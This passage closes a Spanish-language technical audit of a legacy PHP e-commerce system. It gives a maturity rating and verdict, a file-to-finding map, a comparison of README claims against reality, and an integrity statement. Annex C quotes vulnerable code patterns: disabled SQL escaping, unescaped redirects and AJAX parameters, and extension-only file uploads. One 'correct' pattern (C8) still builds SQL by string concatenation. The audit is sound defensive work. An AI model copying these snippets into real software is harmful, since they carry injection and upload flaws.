| **N4 — Optimizado** | Observabilidad completa, accesibilidad y SEO verificados de forma continua, dependencias auditadas | No (objetivo de Fase 4) |

**Valoración: N1 consolidado, con dos componentes en N0.** El sistema está en N1 porque hay
control de versiones real (94 commits, ramas, remoto), documentación de despliegue y conciencia
documentada de los defectos. Los dos componentes por debajo de N1 son: **gestión de secretos**
(secretos publicados, sin rotación ni política) y **capacidad de recuperación** (sin respaldos
verificados ni restauración probada). El paso de N1 a N2 es alcanzable con las acciones de §20.1 y
§20.2 sin cambiar de tecnología.

### 23.11 Dictamen

> **El sistema Fonarte Latino es un monolito PHP heredado, funcional en su dominio pero no
> seguro, no ejecutable en versiones soportadas de PHP y sin mecanismos de control que permitan
> modificarlo con bajo riesgo. Se emite dictamen DESFAVORABLE para cualquier desarrollo de nuevas
> funcionalidades o cambio de plataforma hasta completar la Fase 0, y dictamen FAVORABLE para una
> evolución incremental sobre la arquitectura actual, condicionada a la ejecución de las fases 0 a
> 4 en el orden propuesto. No existe evidencia que justifique una reescritura tecnológica; la
> inversión debe dirigirse a cerrar los defectos transversales (datos, autorización, vista), que
> son la causa común de la mayoría de los 91 hallazgos registrados.**

---

## 24. Anexos técnicos

### Anexo A — Mapa de archivos críticos

| Archivo | Líneas aprox. | Rol | Hallazgos |
|---|---|---|---|
| `Connections/conexion.php` | 42 | Configuración de BD (3 entornos comentados) | SEC-002, ARC-003, §10.7 |
| `login.php` | 248 | Autenticación administrativa | SEC-006, SEC-008, SEC-021, SEC-025 |
| `cuenta.php` | ~330 | Autenticación de clientes | SEC-007, SEC-008, SEC-027 |
| `producto_detalle.php` | 584 | Ficha y alta de carrito | SEC-017, SEC-016, PHP-004, SEO-002/003 |
| `ajax_contenido_selecciona_dir.php` | 369 | Cálculo de totales y alta de pedido | SEC-012, DB-006, §10.6 |
| `ajax_contenido_ticket.php` | 338 | Ticket, aprobación de pago, correo | SEC-010, SEC-011, SEC-015 |
| `ajax_contenido_borra_prod.php` | 146 | Borrado lógico de producto | SEC-009, SEC-012, SEC-014 |
| `reporte_excel.php` | ~200 | Exportación de pedidos | SEC-013 |
| `pago.php` | ~600 | Checkout y cupones | SEC-012, ARC-001 |
| `index.php` | 608 | Inicio | PHP-001, PERF-003/004, SEC-016, SEO-003 |
| `catalogo.php` | 356 | Catálogo paginado | PHP-001, SEC-012, PERF-005 |
| `js_despliega_art.php` | ~260 | Búsqueda incremental (SQL + HTML) | SEC-012, JS-003, JS-004 |
| `estilos.php` | ~300 | CSS inline global | PERF-006, CSS-004 |
| `alertas.php` | ~120 | Mensajes flash por código | **Conservar** |
| `sube_foto_portada.php` | 48 | Carga de archivos | SEC-020 |
| `configuraciones_email.php` | 34 | Credenciales SMTP y asuntos | SEC-003 |
| `procesa.php` / `registrate_procesa.php` | 98 / 146 | Alta de comentarios y usuarios | SEC-004, SEC-008, JS-006 |
| `admin_ver_producto_otro.php` | 504 | Edición de producto alternativo | PHP-002 |
| `admin_precio_envios.php` | ~360 | Tarifas de envío | PHP-003 |

### Anexo B — Correspondencia entre la documentación del proyecto y la realidad

| Afirmación del `README.md` | Realidad verificada | Referencia |
|---|---|---|
| «PHP 7.4 – 8.1» | No ejecutable en ≥ 7 | PHP-001, PHP-002, MNT-007 |
| «Prepared Statements en todo el sitio» | 0 consultas preparadas | SEC-012, DB-006 |
| «Token CSRF en todos los formularios POST» | 0 tokens | SEC-018 |
| «`includes/` con db.php, csrf.php, head_meta.php…» | Carpeta vacía | ARC-004 |
| «`api/` con 3 endpoints» | No existe | ARC-004 |
| «`robots.txt`, `sitemap.xml`» | No existen | SEO-001 |
| «PHPMailer 5.x» | 5.2.16 (EOL) | MNT-007 |
| «Cron: check_streaming_links, cleanup_carrito» | No existen | OPS-006 |
| «Bootstrap 3.3.x» | 3.3.6 (confirmado) | §5.1 |
| «jQuery 1.11.x» | 1.11.1 + 1.12.0 + 1.6.4 | JS-001 |
| «Base de datos `fonartecommerce`» | Confirmado | §10.1 |
| «`$ruta_absoluta` por entorno» | Confirmado (por comentarios) | ARC-003 |
| «Hosting: DreamHost Shared» | No verificable desde el repositorio | §3.2 |
| «Tablas `pedido` con `DECIMAL`» | Son `int` | DB-003 |

### Anexo C — Patrones de código repetidos (referencia rápida para el desarrollador)

**C1. Escapado SQL neutralizado** (60 archivos)
```php
#$theValue = function_exists("mysql_real_escape_string") ? mysql_real_escape_string($theValue) : mysql_escape_string($theValue);
case "text": $theValue = ($theValue != "") ? "'" . $theValue . "'" : "NULL";   // no escapa
```

**C2. Guarda de autorización** (definida en 22 archivos, aplicada en 19 páginas) — correcta, debe centralizarse
```php
if (!((isset($_SESSION['MM_Username_Panel'])) && (isAuthorized("", $MM_authorizedUsers, ...)))) { … }
```

**C3. Error no controlado** (267 ocurrencias)
```php
mysqli_query($conexion, $sql) or die(mysqli_error($conexion));
```

**C4. Redirección por JavaScript** (87 ocurrencias)
```php
?><script type="text/javascript">window.location="<?php echo $urldestino; ?>";</script><?php
```

**C5. Doble conversión de codificación inútil** (238 usos de las funciones)
```php
echo utf8_encode(utf8_decode($row['artista']));   // idéntico a $row['artista']
```

**C6. Petición AJAX sin control** (19 ocurrencias)
```js
$('#destino').load('endpoint.php?param=' + valor);   // sin debounce, sin encodeURIComponent, sin .fail()
```

**C7. Carga de archivo sin control** (4 archivos)
```php
$extension1 = end(explode('.', $nombre1));           // solo valida la extensión
move_uploaded_file($tmp, "img/caratulas/" . date('Y_m_d_H_i_s') . "__" . $nombre1);
```

**C8. Patrón correcto a replicar** (filtrado por sesión, `direcciones_envio.php`)
```php
$query_ExisteDireccion = "SELECT * FROM direcciones where id_usr=" . $_SESSION['USUARIO_ECOMMERCE']['id'];
```

**C9. Patrón correcto a replicar** (mensajes flash por lista blanca, `alertas.php`)
```php
switch ($_GET['alerta']) { case 1: $msj = '…'; $clase = '…'; break; … }
```

### Anexo D — Evidencias auxiliares y documentos homologados en `auditoria_tecnica/`

| Archivo | Contenido |
|---|---|
| `auditoria_tecnica/evidencias/RESULTADOS_HERRAMIENTAS.md` | Registro de las 10 pruebas ejecutadas, con comandos, salidas y tablas de resultados |
| `auditoria_tecnica/evidencias/probe_php82.php` | Sonda reproducible de existencia de funciones y deprecaciones en PHP 8.2 |
| `auditoria_tecnica/implementation_plan.md` | Plan Maestro v3.1 consolidado y homologado que absorbe este dictamen y registra el avance |
| `auditoria_tecnica/plan_php8/` | Plan específico de migración PHP 8 / seguridad (`T-001`–`T-045`) y anexos `SEC-*` / `CMP-*` / `REG-*` |
| `auditoria_tecnica/.htaccess` | Bloqueo HTTP (`Require all denied`) para aislar toda la documentación técnica |

### Anexo E — Declaración de integridad del análisis

- No se modificó ningún archivo del código fuente, configuración, base de datos ni recurso del
  proyecto.
- No se ejecutó código funcional del repositorio; solo `php -l` (parser) y una sonda propia fuera
  del árbol de la aplicación.
- No se conectó a ninguna base de datos ni se ejecutó ninguna sentencia SQL.
- No se envió ninguna solicitud al sitio en producción ni a sistemas de terceros.
- No se reprodujo ningún secreto, credencial ni dato personal en este documento.
- Los archivos creados por la auditoría son exclusivamente este dictamen y los dos archivos de
  evidencia del Anexo D, todos ellos nuevos y sin sobrescribir documentos existentes.
- El repositorio no contiene `DICTAMEN_TECNICO.md` previo: se verificó antes de escribir.

---

*Fin del dictamen técnico. Documento generado el 2026-10-21 sobre el commit `d11be37` de la rama
`develop`. Las conclusiones marcadas como Probables o Pendientes de verificación requieren las
pruebas de §22 para su cierre definitivo.*
